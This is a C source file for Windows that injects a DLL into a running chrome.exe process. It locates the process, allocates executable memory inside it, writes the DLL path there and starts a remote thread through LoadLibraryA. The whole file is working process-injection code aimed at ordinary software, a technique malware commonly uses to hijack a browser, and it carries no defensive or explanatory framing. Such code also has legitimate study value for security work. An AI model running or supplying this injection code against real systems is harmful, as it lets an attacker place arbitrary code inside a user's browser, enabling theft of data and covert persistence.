# include <Windows.h>
# include <stdio.h>
# include <stdlib.h>
# include <stdbool.h>
# include <string.h>
# include <tlhelp32.h>

# define DLL_PATH_SIZE 200
# define DLL_NAME "mydll.dll"
# define APPLICATION_NAME "chrome.exe"

 
int findMyProc(const char *procname) {

  HANDLE hSnapshot;
  PROCESSENTRY32 pe;
  int pid = 0;
  BOOL hResult;

  // snapshot of all processes in the system
  hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
  if (INVALID_HANDLE_VALUE == hSnapshot) return 0;

  // initializing size: needed for using Process32First
  pe.dwSize = sizeof(PROCESSENTRY32);

  // info about first process encountered in a system snapshot
  hResult = Process32First(hSnapshot, &pe);

  // retrieve information about the processes
  // and exit if unsuccessful
  while (hResult) {
    // if we find the process: return process ID
    if (strcmp(procname, pe.szExeFile) == 0) {
      pid = pe.th32ProcessID;
      break;
    }
    hResult = Process32Next(hSnapshot, &pe);
  }

  // closes an open handle (CreateToolhelp32Snapshot)
  CloseHandle(hSnapshot);
  return pid;
}


int main(int argc, char const *argv[])
{
    // Get the DLL path :)
    LPSTR dllPath = (LPSTR)malloc(DLL_PATH_SIZE * sizeof(CHAR)); 
    DWORD res = GetFullPathNameA(DLL_NAME, DLL_PATH_SIZE, dllPath, NULL);

    // get kernel dll
    HMODULE hModule = GetModuleHandle("Kernel32.dll");
    // Get the address of LoadLibraryA function (The adress is the same for all the processes).
    LPVOID addressLoadLibrary = (LPVOID)GetProcAddress(hModule, "LoadLibraryA");

    // Open remote process ID
    INT processId = findMyProc(APPLICATION_NAME);
    if (processId == 0)
    {
        printf("Cannot find a propper appliction id\n");
        return 1;
    }
    // get a handle to the remote Procces
    HANDLE remoteProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId);
    if (remoteProcess == NULL) {
        printf("Cannot open remote process. Error number (%lu).\n", GetLastError());
        return 1;
    }

    // allocate virtual memory in a the remote process :)
    LPVOID dllPathAddress = (LPVOID)VirtualAllocEx(remoteProcess, NULL, (DLL_PATH_SIZE * sizeof(CHAR)), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (dllPathAddress == NULL){
        printf("Cannot allocate memory in the remote Process. Error number (%lu).\n", GetLastError());
        return 1;
    }
    
    // Write to the remote process the DLL PATH :)
    BOOL check = WriteProcessMemory(remoteProcess, dllPathAddress, (LPCVOID)dllPath, DLL_PATH_SIZE * sizeof(CHAR), NULL);
    if (check == 0) {
        printf("Cannot write to remote process. Error number (%lu).\n", GetLastError());
        return 1;
    }
    
    // create a new thread in remote procces that runs our dll 
    HANDLE hThread = CreateRemoteThread(
        remoteProcess,
        NULL,
        0, 
        addressLoadLibrary,
        dllPathAddress,
        0,
        NULL
    );
    if (hThread == NULL)
    {
        printf("Cannot create a new thread in the remote process. Error number (%lu).\n", GetLastError());
        return 1;
    }
    
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(remoteProcess);
    CloseHandle(hThread);
    free(dllPath); 
    return 0;
}


